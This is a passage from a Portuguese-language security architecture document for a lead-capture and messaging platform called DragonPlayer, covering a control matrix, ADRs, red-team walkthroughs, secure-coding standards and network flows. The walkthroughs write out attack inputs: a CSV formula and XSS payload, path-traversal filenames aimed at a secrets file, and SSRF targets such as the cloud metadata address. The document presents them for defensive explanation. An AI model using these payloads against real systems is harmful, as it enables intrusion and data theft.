| :--- | :--- | :--- | :--- | :--- | :--- | :--- |
| **SEC-01** | Sigilo contratual e zero exposição de código/segredos/PII no portfólio | Info. Disclosure | NDA + LGPD + Lei 9.609/98 | Pipeline de Sanitização em 5 Estágios + `LICENSE-NDA.md` | Gate 4 (Anti-Segredos) | Documentação `TLP:CLEAR` |
| **SEC-02** | Proteção em repouso de credenciais Telegram, WhatsApp, Evolution, NixPay e Webhooks | Tampering / Info. Disc. | OWASP A02 / ASVS V6 / NIST 800-38D | `server/security/crypto.ts` (AES-256-GCM, IV 12B CSPRNG, `authTag`) | `NEG-CRY-01`..`05` | Envelopes `v1:` + mascaramento GET |
| **SEC-03** | Isolamento físico e permissões restritas das chaves mestras | Info. Disclosure | OWASP A02 / ASVS V6 / NIST 800-57 | `server/data/.secrets.json` (`0600`) fora do webroot | `NEG-CRY-07` | `stat 0600` + retorno `404`/`403` |
| **SEC-04** | Autenticação administrativa resistente a forja e timing attacks | Spoofing / Elev. Priv. | OWASP A07 / ASVS V2, V3 | `server/security/authMiddleware.ts` (HMAC-SHA-256 + `timingSafeEqual` + `jti`) | `NEG-AUTH-01`..`03`, `07`, `08` | `HistoryTab` (`AUTH_*`) |
| **SEC-05** | Isolamento estrito entre Área Pública, `UserDashboard` e `AdminPanel` | Elev. Priv. / Info. Disc. | OWASP A01 / ASVS V4 | Middlewares por zona + filtro `ownerId` anti-IDOR + UUID v4 | `NEG-AUTH-04`..`06` | `AUTH_ACCESS_DENIED` |
| **SEC-06** | Autenticidade, anti-replay e idempotência de webhooks NixPay | Spoofing / Tampering | OWASP A04, A08 / ASVS V11, V13 | HMAC sobre `rawBody` + janela ±300s + `UNIQUE eventId` SQLite + FSM | `NEG-WH-01`..`04` | `WH_NIXPAY_*` + Alerta Telegram |
| **SEC-07** | Autenticação isolada por origem em `/api/webhooks/capture/:sourceId` | Spoofing / DoS | OWASP A01, A04 / ASVS V13 | Token por `sourceId` cifrado + `zod` v4 + Rate Limiting por origem | `NEG-WH-05`..`06` | `WH_CAPTURE_AUTH_FAIL` |
| **SEC-08** | Imunidade estrutural a SQL Injection e Mass Assignment | Tampering | OWASP A03 / ASVS V5 | Queries parametrizadas `node:sqlite` + `zod` v4 schema-first + allowlist `ORDER BY` | `NEG-INJ-01`..`02` | Validação `400` + zero SQLi |
| **SEC-09** | Hardening de borda HTTP, anti-XSS, anti-Clickjacking e CORS estrito | Tampering / Info. Disc. | OWASP A03, A05 / ASVS V14 | `helmet` v9 (CSP, HSTS, `DENY`, `nosniff`) + CORS allowlist + React escape | `NEG-INJ-03`, `NEG-ADV-07` | Headers HTTP de produção |
| **SEC-10** | Neutralização de CSV Formula Injection na exportação de leads | Tampering | OWASP A03 / CWE-1236 | Sanitizador de prefixos `=`, `+`, `-`, `@`, `\t`, `\r` + RFC 4180 | `NEG-INJ-04` | `EXPORT_CSV_GENERATED` + CSV seguro |
| **SEC-11** | Segurança em upload em lote (`multer`) para 12.000+ leads | DoS / Tampering | OWASP A04 / ASVS V12 | Limites tamanho/MIME, descarte `originalname`, parsing em chunks + cleanup `finally` | `NEG-INJ-05`..`06` | `IMPORT_BATCH_COMPLETED` |
| **SEC-12** | Conformidade LGPD (Opt-in obrigatório e Lista de Supressão atômica) | Repudiation / Compliance | LGPD Art. 7º, 8º, 18 / Privacy by Design | Verificação atômica pré-disparo + preservação em reimportação + hash na supressão | `NEG-ADV-03`..`04` | `LGPD_OPT_OUT_APPLIED` / `SUPPRESSED` |
| **SEC-13** | Proteção contra SSRF em Webhooks HTTP de campanhas | Info. Disclosure | OWASP A10 / ASVS V13 | Resolução DNS prévia + bloqueio RFC 1918/loopback/`169.254.169.254` + HTTPS | `NEG-ADV-01`..`02` | `SSRF_TARGET_BLOCKED` + Telegram |
| **SEC-14** | Isolamento de instâncias `playwright-core` e limpeza de processos órfãos | Info. Disc. / DoS | OWASP A04, A05 / ASVS V14 | `server/data/instances/<uuid>/user-data` + snapshots AES-256-GCM + `tini`/reaper | `NEG-INJ-06`, `NEG-ADV-06` | `PW_ORPHAN_REAPED` |
| **SEC-15** | Hardening do container Docker em produção | Elev. Priv. / DoS | CIS Docker Benchmark / OWASP A05 | Usuário não-root, `cap_drop: ALL`, `no-new-privileges`, volume `0700`, cgroups | Inspeção Docker | Config endurecida validada |
| **SEC-16** | Rate Limiting multicamada, Backoff Exponencial e Circuit Breaker | DoS / Reputation | OWASP A04 / API4:2023 | Limites por minuto/dia por canal + backoff com jitter + pausa automática | `NEG-ADV-05` | `CB_CAMPAIGN_PAUSED` + Telegram |
| **SEC-17** | Redução de superfície no cliente (SPA) | Info. Disc. / Tampering | OWASP A02, A07 / ASVS V3 | `src/security/e2ee.ts`, `secureStorage.ts`, `securityGuard.ts` | `NEG-CRY-06` | Wipe em `401` + integridade storage |
| **SEC-18** | Auditoria forense e resposta estruturada a incidentes | Repudiation / Detection | OWASP A09 / NIST SP 800-61 | `HistoryTab` + alertas Telegram sanitizados + Runbooks A–E | Simulação Tabletop | Logs sanitizados (zero secrets) |

### D.2 Guia de Evidências para Due Diligence Técnica e Auditoria Corporativa

Em cenários de auditoria de clientes enterprise, parceiros de pagamento (NixPay) ou processos de recrutamento técnico avançado, a validação da postura de segurança do DragonPlayer pode ser conduzida em **dois níveis** respeitando integralmente o NDA:

1. **Nível Público / Portfólio (Aberto via este Repositório):**
   - Inspeção completa desta arquitetura defensiva (`docs/SECURITY_AND_NDA.md`), da modelagem STRIDE, do mapeamento OWASP Top 10 / ASVS L2, da matriz de testes negativos (`NEG-*`), dos fluxos criptográficos e da conformidade LGPD.
   - Verificação do termo de confidencialidade e propriedade intelectual em [LICENSE-NDA.md](../LICENSE-NDA.md).
2. **Nível Corporativo Restrito (Sob Autorização da Empresa Controladora — Dragon Play):**
   - Execução da suíte automatizada de testes negativos em ambiente isolado de homologação com dados 100% sintéticos.
   - Inspeção de configuração de runtime Docker (`docker inspect`), verificação de permissões de volumes (`0700`/`0600`), headers HTTP reais de borda e relatório sanitizado de `npm audit`.

### D.3 *Security Roadmap* — Evolução para Escala Multi-Tenant & Alta Disponibilidade

Embora a arquitetura atual do DragonPlayer atenda com folga ao perfil operacional de produção sob container único endurecido com `node:sqlite`, a engenharia foi desenhada com fronteiras limpas (`crypto.ts`, `authMiddleware.ts`, camada de persistência isolada) para suportar evoluções futuras caso o ecossistema Dragon Play escale para múltiplos clusters ou operação multi-tenant:

| Horizonte | Evolução de Segurança Planejada | Benefício Arquitetural |
| :--- | :--- | :--- |
| **Curto Prazo** | **MFA (TOTP / WebAuthn — Passkeys)** obrigatório para operadores no `AdminPanel` | Elimina risco de comprometimento de conta administrativa por roubo de senha (*credential stuffing* / phishing). |
| **Curto Prazo** | **WAF Gerenciado na Borda** (Cloudflare / equivalente) com regras de bot management e Geo/ASN rate limiting | Absorve ataques volumétricos DDoS e floods de captura antes de atingir o container Docker. |
| **Médio Prazo** | **Integração com KMS Externo / Vault** (AWS KMS, GCP KMS ou HashiCorp Vault) via *Envelope Encryption* | Substitui o arquivo local `.secrets.json` por módulos HSM gerenciados com auditoria nativa de acesso à chave mestra. |
| **Médio Prazo** | **Exportação de Logs de Segurança para SIEM Externo** (imutabilidade WORM) | Garante retenção forense fora do host da aplicação, resistindo até mesmo a comprometimento total do servidor. |
| **Longo Prazo** | **Pentest Independente Anual (Black-Box / Grey-Box)** + Migração opcional para PostgreSQL com RLS (*Row-Level Security*) | Validação externa independente de controles críticos e isolamento criptográfico/lógico nativo para múltiplos tenants. |

---

*Documento elaborado por **Daniel Sobral** — Arquitetura de Segurança & Engenharia Full-Stack do **DragonPlayer** (Ecossistema **Dragon Play** — Contrato Freelance sob NDA).*

---

## Apêndice E — Registros de Decisão Arquitetural de Segurança (*Security ADRs*)

Decisões de segurança em produção envolvem trade-offs concretos entre proteção, performance, simplicidade operacional e manutenibilidade. Os **Security Architecture Decision Records (ADRs)** abaixo documentam o racional técnico por trás das oito decisões estruturais mais importantes do DragonPlayer.

### ADR-SEC-01 — Criptografia Autenticada AES-256-GCM Nativa (`node:crypto`) em `server/security/crypto.ts`

- **Status:** Aceito e Implementado em Produção.
- **Contexto:** O DragonPlayer armazena tokens de alto impacto financeiro e reputacional (Telegram Bot Token, WhatsApp Business Cloud API Access Token, Evolution API Key, chaves NixPay, Bearer tokens de webhooks) e snapshots de sessão do `playwright-core`.
- **Alternativas Avaliadas:**
  1. Armazenar credenciais em texto claro confiando apenas na permissão de disco do container. *(Rejeitada — falha única de backup ou acesso ao SQLite comprometeria todos os canais.)*
  2. Usar AES-256-CBC sem MAC ou com biblioteca criptográfica JS terceira (`crypto-js`). *(Rejeitada — vulnerável a Padding Oracle sem Encrypt-then-MAC e adiciona dependência terceira não auditada.)*
  3. **AES-256-GCM (AEAD) usando exclusivamente `node:crypto` nativo** com IV único de 12 bytes CSPRNG e verificação estrita de `authTag` de 16 bytes. *(Escolhida.)*
- **Consequências e Trade-offs:**
  - *Positivas:* Confidencialidade e integridade simultâneas, aceleração AES-NI nativa, zero dependências npm externas, detecção imediata de adulteração em disco.
  - *Cuidados Operacionais:* Exige disciplina absoluta de geração de IV único por operação (nunca reutilizar nonce) e proteção estrita da chave mestra em `server/data/.secrets.json`.

### ADR-SEC-02 — Tokens Administrativos HMAC-SHA-256 com `crypto.timingSafeEqual` e Revogação por `jti`

- **Status:** Aceito e Implementado em Produção.
- **Contexto:** O `AdminPanel` precisa de autenticação leve, rápida e auditável para proteger operações críticas (disparos em massa, gestão de integrações e exportação CSV), sem introduzir complexidade ou vulnerabilidades históricas de parsers JWT genéricos.
- **Alternativas Avaliadas:**
  1. Cookies de sessão simples sem assinatura criptográfica forte ou sem proteção CSRF. *(Rejeitada — aumenta risco de CSRF em SPA.)*
  2. Biblioteca JWT genérica aceitando múltiplos algoritmos dinamicamente. *(Rejeitada — histórico frequente de falhas de confusão de algoritmo e dependências transitivas.)*
  3. **Token assinado HMAC-SHA-256 próprio sobre `node:crypto`** com algoritmo fixado no servidor, comparação em tempo constante (`crypto.timingSafeEqual`), expiração estrita (`exp`), identificador único (`jti`) para revogação e transmissão via header `Authorization: Bearer`. *(Escolhida.)*
- **Consequências e Trade-offs:**
  - *Positivas:* Código pequeno e 100% auditável, imune a CSRF clássico e *algorithm confusion*, suporte a *kill switch* global via rotação de `ADMIN_HMAC_SECRET`.
  - *Cuidados Operacionais:* Requer manutenção limpa da estrutura de revogação de `jti` até a expiração natural do TTL do token.

### ADR-SEC-03 — Isolamento de Chaves Mestras em `server/data/.secrets.json` (`0600`) com *Split Custody*

- **Status:** Aceito e Implementado em Produção.
- **Contexto:** Ambientes auto-hospedados em Docker frequentemente cometem o erro de incluir segredos em `Dockerfile`, `docker-compose.yml` versionado ou em variáveis acessíveis a processos paralelos.
- **Alternativas Avaliadas:**
  1. Hardcode de chaves padrão ou fallback no código-fonte. *(Terminantemente rejeitada.)*
  2. Salvar a chave mestra dentro do próprio banco `node:sqlite`. *(Rejeitada — anula a criptografia em repouso se o arquivo SQLite vazar.)*
  3. **Volume isolado dedicado (`server/data/.secrets.json`) fora de diretórios públicos**, permissão POSIX `0600`, geração via CSPRNG no bootstrap seguro e backup em custódia separada (*Split Custody*). *(Escolhida.)*
- **Consequências e Trade-offs:**
  - *Positivas:* Proteção efetiva contra vazamento de dumps SQLite e contra exposição por erro de configuração estática do Express; migração futura para KMS externo encapsulada em `crypto.ts`.
  - *Cuidados Operacionais:* Operadores devem seguir rigorosamente a política de *Split Custody* ao configurar rotinas de backup.

### ADR-SEC-04 — Persistência com Driver Nativo `node:sqlite` (Prepared Statements + WAL + `secure_delete = ON`)

- **Status:** Aceito e Implementado em Produção.
- **Contexto:** A aplicação requer persistência transacional confiável para checkout NixPay (idempotência), base de 12.000+ leads, Lista de Supressão LGPD e `HistoryTab`, mantendo implantação enxuta em container único.
- **Alternativas Avaliadas:**
  1. Banco relacional exposto em rede TCP interna sem TLS dedicado. *(Rejeitada para este perfil — aumenta superfície de rede, gestão de credenciais adicionais e complexidade operacional.)*
  2. ORM dinâmico com concatenação ad-hoc de filtros. *(Rejeitada — maior risco de SQLi em cláusulas dinâmicas e overhead em lotes de 12.000+ leads.)*
  3. **`node:sqlite` nativo com queries 100% parametrizadas**, `WAL`, `foreign_keys = ON`, `busy_timeout = 5000` e `secure_delete = ON`. *(Escolhida.)*
- **Consequências e Trade-offs:**
  - *Positivas:* Zero porta TCP de banco exposta, imunidade estrutural a SQL Injection, eliminação física de páginas apagadas (LGPD) e altíssima velocidade em transações locais.
  - *Cuidados Operacionais:* Exige transações curtas fora de I/O de rede e chunking na importação de 12.000+ leads para evitar contenção de escrita.

### ADR-SEC-05 — Verificação Atômica de Opt-out LGPD + Retenção por Hash Criptográfico na Supressão

- **Status:** Aceito e Implementado em Produção.
- **Contexto:** Campanhas omnichannel podem levar horas para concluir disparos em listas grandes; titulares podem solicitar descadastramento durante a execução ou pedir eliminação total de dados (Art. 18, VI da LGPD).
- **Alternativas Avaliadas:**
  1. Filtrar Opt-out apenas no momento da criação da campanha. *(Rejeitada — janela de corrida permite enviar mensagem horas após o titular ter pedido descadastramento.)*
  2. Apagar completamente qualquer registro do titular na eliminação sem manter hash de supressão. *(Rejeitada — futuras importações CSV reativam o contato indevidamente.)*
  3. **Consulta atômica na Lista de Supressão imediatamente antes de cada envio individual** + preservação de Opt-out em reimportações + retenção mínima de digest HMAC na eliminação. *(Escolhida.)*
- **Consequências e Trade-offs:**
  - *Positivas:* Conformidade robusta com LGPD e políticas anti-spam da Meta/Telegram; prova documental auditável na `HistoryTab`.
  - *Cuidados Operacionais:* Exige normalização canônica estrita (E.164 / lowercase) em todos os pontos de entrada para evitar duplicidades semânticas.

### ADR-SEC-06 — Isolamento de Perfis `playwright-core` por Diretório UUID + Snapshots Cifrados

- **Status:** Aceito e Implementado em Produção.
- **Contexto:** Múltiplas instâncias de automação web coexistem no mesmo container Docker; vazamento de cookies entre sessões ou acúmulo de processos órfãos do Chromium causaria incidente grave de segurança e disponibilidade.
- **Alternativas Avaliadas:**
  1. Reutilizar um único perfil Chromium alternando cookies em memória. *(Rejeitada — alto risco de contaminação cruzada de `IndexedDB`, cache e `Service Workers`.)*
  2. Salvar snapshots de sessão em JSON puro no disco. *(Rejeitada — exposição direta de tokens de sessão em backups.)*
  3. **Diretório físico segregado `server/data/instances/<uuid>/user-data`**, validação anti-Path Traversal, snapshots cifrados em AES-256-GCM e gerenciamento de processos órfãos com `tini`/reaper. *(Escolhida.)*
- **Consequências e Trade-offs:**
  - *Positivas:* Isolamento determinístico entre instâncias e proteção contra sequestro de sessão em repouso.
  - *Cuidados Operacionais:* Requer dimensionamento explícito de `mem_limit`, `shm_size` e `pids_limit` no container Docker proporcional ao número máximo de instâncias simultâneas.

### ADR-SEC-07 — Circuit Breaker Omnichannel com Backoff Exponencial e Pausa Automática

- **Status:** Aceito e Implementado em Produção.
- **Contexto:** APIs de mensageria (WhatsApp Business Cloud API, Evolution API, Telegram) penalizam severamente clientes que continuam disparando em alta taxa após erros `429`, `401` ou `403`, podendo banir contas comerciais da empresa.
- **Alternativas Avaliadas:**
  1. Retry fixo agressivo até esgotar a fila. *(Rejeitada — agrava incidentes e acelera banimento de números/bots.)*
  2. **Limites por minuto e diários por canal + Backoff Exponencial com Jitter + Circuit Breaker (`CLOSED` -> `OPEN` -> `HALF_OPEN`)** com pausa automática da campanha e alerta Telegram. *(Escolhida.)*
- **Consequências e Trade-offs:**
  - *Positivas:* Protege reputação de domínio/número, evita desperdício de recursos e preserva checkpoint exato para retomada sem duplicação.
  - *Cuidados Operacionais:* Requer calibração periódica dos limiares conforme o crescimento dos tiers de envio da conta comercial.

### ADR-SEC-08 — Camada Defensiva Client-Side (`e2ee.ts`, `secureStorage.ts`, `securityGuard.ts`) como *Defense-in-Depth*

- **Status:** Aceito e Implementado em Produção.
- **Contexto:** O frontend SPA concentra fluxos públicos e administrativos no navegador do usuário/operador.
- **Alternativas Avaliadas:**
  1. Guardar tokens e estado operacional em texto claro no `localStorage` sem validação de integridade ou limpeza em `401`. *(Rejeitada — superfície desnecessariamente exposta.)*
  2. Confiar na criptografia client-side como substituta da segurança do servidor. *(Rejeitada — viola o princípio fundamental "never trust the client".)*
  3. **Módulos dedicados `e2ee.ts`, `secureStorage.ts` e `securityGuard.ts`** atuando explicitamente como redução de superfície complementar sobre a autoridade exclusiva do backend. *(Escolhida.)*
- **Consequências e Trade-offs:**
  - *Positivas:* Eleva significativamente o custo de ataques oportunistas no navegador, garante limpeza imediata em revogação de sessão e reforça proteção contra Clickjacking/contexto inseguro.
  - *Cuidados Operacionais:* Mantém fronteira conceitual clara para que nenhum desenvolvedor mova lógica autoritativa de segurança para o frontend.

---

## Apêndice F — Simulação de Cenários de Ataque (*Red Team Walkthroughs* Sanitizados)

Para validar a eficácia integrada das múltiplas camadas defensivas (*Defense-in-Depth*), os cinco cenários abaixo ilustram passo a passo como cadeias de ataque realistas contra o DragonPlayer são neutralizadas, auditadas e alertadas. Todos os identificadores são inteiramente fictícios.

### Cenário RT-01 — Tentativa de Fraude Financeira Combinada no Checkout NixPay

- **Objetivo do Atacante:** Obter acesso gratuito na `UserDashboard` sem concluir o pagamento real.
- **Cadeia de Ataque Simulada:**
  1. *Etapa 1 (Parameter Tampering):* Atacante intercepta a criação do checkout e envia `{"planId": "pro", "amount": 1, "status": "paid"}`.
     - **Defesa Acionada:** `zod` v4 descarta os campos não permitidos `amount` e `status`; o backend busca o preço autoritativo do plano `pro` no `node:sqlite` e cria a cobrança NixPay no valor integral.
  2. *Etapa 2 (Webhook Forgery):* Atacante envia `POST /api/webhooks/nixpay` forjado com `status: "paid"` e assinatura HMAC aleatória.
     - **Defesa Acionada:** Verificação de HMAC sobre `rawBody` com `crypto.timingSafeEqual` falha imediatamente -> resposta `401 Unauthorized` -> registro `WH_NIXPAY_SIG_INVALID` na `HistoryTab` -> alerta crítico no Telegram.
  3. *Etapa 3 (Replay + Race Condition):* Atacante tenta reenviar um evento antigo ou disparar 5 requisições paralelas.
     - **Defesa Acionada:** Janela anti-replay (±300s) bloqueia eventos expirados; restrição `UNIQUE(eventId)` dentro de transação atômica no `node:sqlite` garante processamento estritamente único.
- **Resultado Final:** Zero impacto financeiro, zero acesso indevido provisionado, ataque detectado em tempo real.

### Cenário RT-02 — Ataque Combinado de Injeção (CSV Formula + XSS + Path Traversal)

- **Objetivo do Atacante:** Comprometer a estação de trabalho de um operador do `AdminPanel` ou sobrescrever arquivos no servidor.
- **Cadeia de Ataque Simulada:**
  1. *Etapa 1 (Cadastro Malicioso na Landing Page):* Atacante cadastra lead com nome `=CMD|' /C calc'!A0<script>alert(1)</script>`.
     - **Defesa Acionada:** Ao visualizar no `AdminPanel`, React escapa `<script>` e a CSP do `helmet` v9 bloqueia execução inline. Ao exportar o CSV, o sanitizador de exportação detecta o prefixo `=` e neutraliza a célula com apóstrofo simples (`'=CMD|...`) encapsulado em RFC 4180.
  2. *Etapa 2 (Upload Hostil no `multer`):* Tentativa de enviar arquivo renomeado `../../.secrets.json` contendo payload executável disfarçado de `.csv`.
     - **Defesa Acionada:** `multer` descarta `originalname`, valida tamanho/MIME/estrutura CSV, rejeita o arquivo malformado com `400`/`413` e limpa o buffer temporário no bloco `finally`.
- **Resultado Final:** Estação do operador protegida, sistema de arquivos do container intacto.

### Cenário RT-03 — Tentativa de Movimentação Lateral via SSRF em Webhook HTTP

- **Objetivo do Atacante:** Usar a funcionalidade de Webhook HTTP de saída para ler metadados da instância em nuvem (`169.254.169.254`) ou sondar serviços internos do host Docker (`127.0.0.1`).
- **Cadeia de Ataque Simulada:**
  1. *Etapa 1 (Cadastro Direto):* Tentativa de cadastrar `http://169.254.169.254/latest/meta-data/`.
     - **Defesa Acionada:** Validador anti-SSRF rejeita protocolo `http:` e bloqueia a faixa link-local `169.254.0.0/16`, registrando `SSRF_TARGET_BLOCKED` + alerta Telegram.
  2. *Etapa 2 (Bypass via Redirect 302 / DNS Rebinding):* Atacante usa domínio público próprio que resolve para IP privado ou retorna `302 Location: http://127.0.0.1:8080/internal`.
     - **Defesa Acionada:** Resolução DNS prévia no momento do disparo bloqueia qualquer IP privado/loopback retornado; redirecionamentos HTTP automáticos estão desabilitados no cliente de saída.
- **Resultado Final:** Rede interna e metadados de nuvem 100% inacessíveis.

### Cenário RT-04 — Tentativa de Sequestro de Sessão `playwright-core` & Exfiltração de `.secrets.json`

- **Objetivo do Atacante:** Extrair cookies de uma instância Playwright ativa ou ler as chaves mestras do servidor.
- **Cadeia de Ataque Simulada:**
  1. *Etapa 1 (Acesso HTTP Direto):* Tentativa de requisitar `/server/data/.secrets.json` ou `/api/admin/instances/../../.secrets.json`.
     - **Defesa Acionada:** `server/data/` não é servido como diretório estático (`404`); parâmetro `:id` exige UUID v4 estrito (`zod` v4) + verificação `path.resolve`.
  2. *Etapa 2 (Adulteração de Snapshot em Disco):* Supondo cenário *Assume Breach* de acesso parcial a um backup de `session.snapshot.enc`.
     - **Defesa Acionada:** Snapshot está cifrado em **AES-256-GCM** cuja chave mestra reside em custódia separada (*Split Custody*). Qualquer tentativa de adulteração invalida a `authTag` e dispara `CRYPTO_INTEGRITY_ERROR` no Telegram.
  3. *Etapa 3 (Escape de Container):* Exploração hipotética de processo Chromium tentando ler arquivos do host ou escalar para `root`.
     - **Defesa Acionada:** Container roda como usuário não-root, `cap_drop: ALL`, `no-new-privileges:true` e diretórios `user-data` isolados por UUID.
- **Resultado Final:** Contenção efetiva em múltiplas camadas mesmo sob premissa de comprometimento parcial.

### Cenário RT-05 — Abuso de Disparo em Massa & Contorno de Opt-out LGPD

- **Objetivo do Atacante / Falha Operacional:** Forçar envio de spam para titulares descadastrados reimportando uma lista antiga de 12.000 leads ou sobrecarregar canais até causar banimento da conta WhatsApp/Telegram.
- **Cadeia de Ataque / Falha Simulada:**
  1. *Etapa 1 (Reimportação de Lista Antiga):* Operador importa CSV de 12.000 leads contendo contatos que já haviam solicitado Opt-out anteriormente.
     - **Defesa Acionada:** O estágio 5 do pipeline de importação preserva integralmente o status `OPT_OUT` existente na Lista de Supressão.
  2. *Etapa 2 (Opt-out Concorrente Durante Campanha):* Titular solicita descadastramento enquanto a campanha está em andamento.
     - **Defesa Acionada:** Antes da transmissão individual, a verificação atômica na Lista de Supressão aborta o disparo (`SUPPRESSED_OPT_OUT`) e registra no histórico do lead.
  3. *Etapa 3 (Degradação / Throttling do Provedor):* API externa começa a responder `429` ou `401` consecutivamente.
     - **Defesa Acionada:** Limites por minuto/dia regulam o ritmo, backoff exponencial com jitter absorve picos transitórios e o **Circuit Breaker** pausa automaticamente a campanha ao atingir o limiar, notificando imediatamente via Telegram.
- **Resultado Final:** Conformidade LGPD preservada, reputação dos canais oficiais protegida e visibilidade operacional total.

---

## Apêndice G — Padrões de Codificação Segura vs. Antipadrões Proibidos (*Secure Coding Standards*)

Este apêndice define o padrão prático de engenharia de segurança adotado durante o desenvolvimento e a manutenção do DragonPlayer. Em revisões de código (*Code Review*), qualquer ocorrência listada na coluna **Antipadrão Proibido** constitui bloqueio imediato (*blocking issue*) de merge.

### G.1 Criptografia em Repouso (`server/security/crypto.ts`)

- **Padrão Aprovado (DragonPlayer):**
  - Utilizar exclusivamente `node:crypto` com `aes-256-gcm`, chave de 256 bits isolada em `server/data/.secrets.json`, IV único de 12 bytes gerado via `crypto.randomBytes(12)` a cada cifragem e verificação obrigatória da `authTag` de 16 bytes na decifragem.
  - Serializar segredos em envelope versionado (`v1:<iv>:<authTag>:<ciphertext>`) para suportar rotação futura sem downtime.
- **Antipadrão Proibido:**
  - Usar `aes-256-cbc` sem autenticação, usar IV estático/zerado/derivado de hash, reutilizar o mesmo IV em atualizações de credencial, empregar `Math.random()` para material criptográfico ou persistir tokens Telegram/WhatsApp/Evolution/NixPay em texto claro no SQLite.

### G.2 Comparação de Assinaturas e Segredos (`server/security/authMiddleware.ts`)

- **Padrão Aprovado (DragonPlayer):**
  - Converter assinatura esperada e assinatura recebida para `Buffer`, verificar igualdade de comprimento (`bufA.length === bufB.length`) e comparar exclusivamente via `crypto.timingSafeEqual(bufA, bufB)`.
  - Fixar o algoritmo `sha256` no servidor e aplicar política *fail-closed* em qualquer erro de decodificação.
- **Antipadrão Proibido:**
  - Comparar assinaturas HMAC, tokens de webhook (`/api/webhooks/capture/:sourceId`) ou tokens administrativos com operadores `===` ou `!==` (vulnerável a *Timing Attacks*), ou aceitar o campo `alg` enviado pelo cliente.

### G.3 Persistência & Consultas SQL (`node:sqlite`)

- **Padrão Aprovado (DragonPlayer):**
  - Compilar *prepared statements* parametrizados (`?` ou `$param`) em 100% das queries.
  - Mapear colunas de ordenação (`ORDER BY`) e filtros dinâmicos através de dicionário estático fechado (*strict allowlist*).
  - Executar operações críticas (reconciliação NixPay, Opt-out + histórico, chunks de 12.000+ leads) dentro de transações atômicas curtas fora de chamadas de rede.
- **Antipadrão Proibido:**
  - Concatenar ou interpolar entrada do usuário em strings SQL (`SELECT ... WHERE email = '${req.body.email}'`), manter transações SQLite abertas aguardando resposta HTTP de APIs externas ou desabilitar `PRAGMA foreign_keys`.

### G.4 Validação de Entrada & Controle de Contratos (`zod` v4)

- **Padrão Aprovado (DragonPlayer):**
  - Definir schemas `zod` v4 explícitos em todas as fronteiras (Landing Page, `UserDashboard`, `AdminPanel`, webhooks NixPay/captação e linhas de CSV), com limites máximos (`max`), tipos estritos e descarte de propriedades desconhecidas (`.strip()` / `.strict()`).
- **Antipadrão Proibido:**
  - Passar `req.body` diretamente para instruções `INSERT`/`UPDATE` (*Mass Assignment*), confiar em preços/descontos enviados pelo frontend ou usar expressões regulares complexas sujeitas a *Catastrophic Backtracking* (ReDoS).

### G.5 Exportação de Planilhas & Anti-CSV Formula Injection

- **Padrão Aprovado (DragonPlayer):**
  - Aplicar sanitizador central em toda célula exportada, prefixando com apóstrofo simples (`'`) qualquer valor iniciado por `=`, `+`, `-`, `@`, `\t` ou `\r` (inclusive após espaços de controle), encapsulando conforme RFC 4180 e servindo com `X-Content-Type-Options: nosniff`.
- **Antipadrão Proibido:**
  - Concatenar campos de leads diretamente separados por vírgula (`lead.name + "," + lead.email`) sem escape de aspas e sem neutralização de prefixos de fórmula.

### G.6 Upload de Arquivos (`multer`) & Manipulação de Caminhos

- **Padrão Aprovado (DragonPlayer):**
  - Configurar `limits.fileSize` e `limits.files: 1`, validar MIME/extensão e estrutura real do CSV, ignorar completamente `file.originalname` para caminhos em disco e garantir remoção de resíduos temporários em bloco `finally`.
- **Antipadrão Proibido:**
  - Usar `path.join(uploadDir, req.file.originalname)` (vulnerável a *Path Traversal*), aceitar uploads sem limite de tamanho ou carregar arquivos inteiros de dezenas de megabytes sem controle de memória.

### G.7 Webhooks HTTP de Saída (Proteção Anti-SSRF)

- **Padrão Aprovado (DragonPlayer):**
  - Exigir esquema `https:` em produção, resolver DNS antes da conexão e rejeitar qualquer IP privado (RFC 1918), loopback (`127.0.0.0/8`, `::1`), link-local (`169.254.0.0/16`, `fe80::/10`) ou multicast; desabilitar redirecionamentos automáticos e impor timeouts estritos e limite de bytes na resposta.
- **Antipadrão Proibido:**
  - Executar `fetch(userProvidedUrl)` diretamente com `redirect: 'follow'` sem inspeção pós-DNS do endereço IP resolvido ou sem timeout.

### G.8 Instâncias `playwright-core` & Ciclo de Vida de Processos

- **Padrão Aprovado (DragonPlayer):**
  - Validar `:id` como UUID v4 estrito (`zod.string().uuid()`), verificar contorno via `path.resolve` dentro de `server/data/instances/<id>/user-data`, cifrar snapshots com `crypto.ts` (AES-256-GCM) e encerrar contextos/processos em `try/finally` com `tini` no Docker.
- **Antipadrão Proibido:**
  - Compartilhar o mesmo diretório `user-data` entre múltiplas instâncias, expor a porta do Chrome DevTools Protocol (`9222`), gravar cookies em JSON claro em pasta pública ou lançar browsers sem timeout e sem rotina de limpeza de órfãos.

### G.9 Logs, Auditoria (`HistoryTab`) & Alertas Telegram

- **Padrão Aprovado (DragonPlayer):**
  - Passar todos os metadados de log e alerta pelo sanitizador central de redação (`[REDACTED]` para chaves sensíveis), registrar `event_id` + `timestamp_utc` + `actor_id` + `outcome` e aplicar agregação/deduplicação em alertas Telegram.
- **Antipadrão Proibido:**
  - Executar `console.log(req.headers)`, logar corpos brutos de webhooks com tokens/PII, retornar `err.stack` em respostas HTTP de produção ou enviar credenciais/dados de leads em alertas do Telegram.

### G.10 Segurança Client-Side (`src/security/*` & React)

- **Padrão Aprovado (DragonPlayer):**
  - Encapsular armazenamento local em `secureStorage.ts` com verificação de integridade e limpeza automática em `401`/logout, validar contexto seguro e proteção anti-iframe em `securityGuard.ts`, empregar Web Crypto API em `e2ee.ts` e renderizar dados externos exclusivamente como texto escapado no React.
- **Antipadrão Proibido:**
  - Usar `dangerouslySetInnerHTML` com dados de leads/UTMs, armazenar tokens administrativos em texto claro no `localStorage` sem controle de expiração ou incluir segredos de backend em variáveis `VITE_*`.

---

## Apêndice H — Arquitetura de Rede, Hardening TLS & Matriz de Fluxos de Firewall

A proteção em nível de aplicação é complementada por uma topologia de rede restritiva baseada no princípio de **Menor Exposição (*Least Network Exposure*)**, garantindo que apenas os fluxos estritamente necessários entrem ou saiam do container do DragonPlayer.

### H.1 Matriz de Fluxos de Rede Permitidos (*Ingress* & *Egress*)

| Direção | Origem | Destino | Porta / Protocolo | Finalidade | Controles de Segurança na Fronteira |
| :---: | :--- | :--- | :---: | :--- | :--- |
| **Ingress** | Internet Pública (Visitantes, Clientes, NixPay, Fontes) | Reverse Proxy de Borda | `443 / TCP (HTTPS TLS 1.3)` | Landing Page, Funil, Checkout, `UserDashboard`, `AdminPanel`, Webhooks | Terminação TLS 1.2+/1.3, HSTS, filtro de tamanho de corpo, rate limiting de borda |
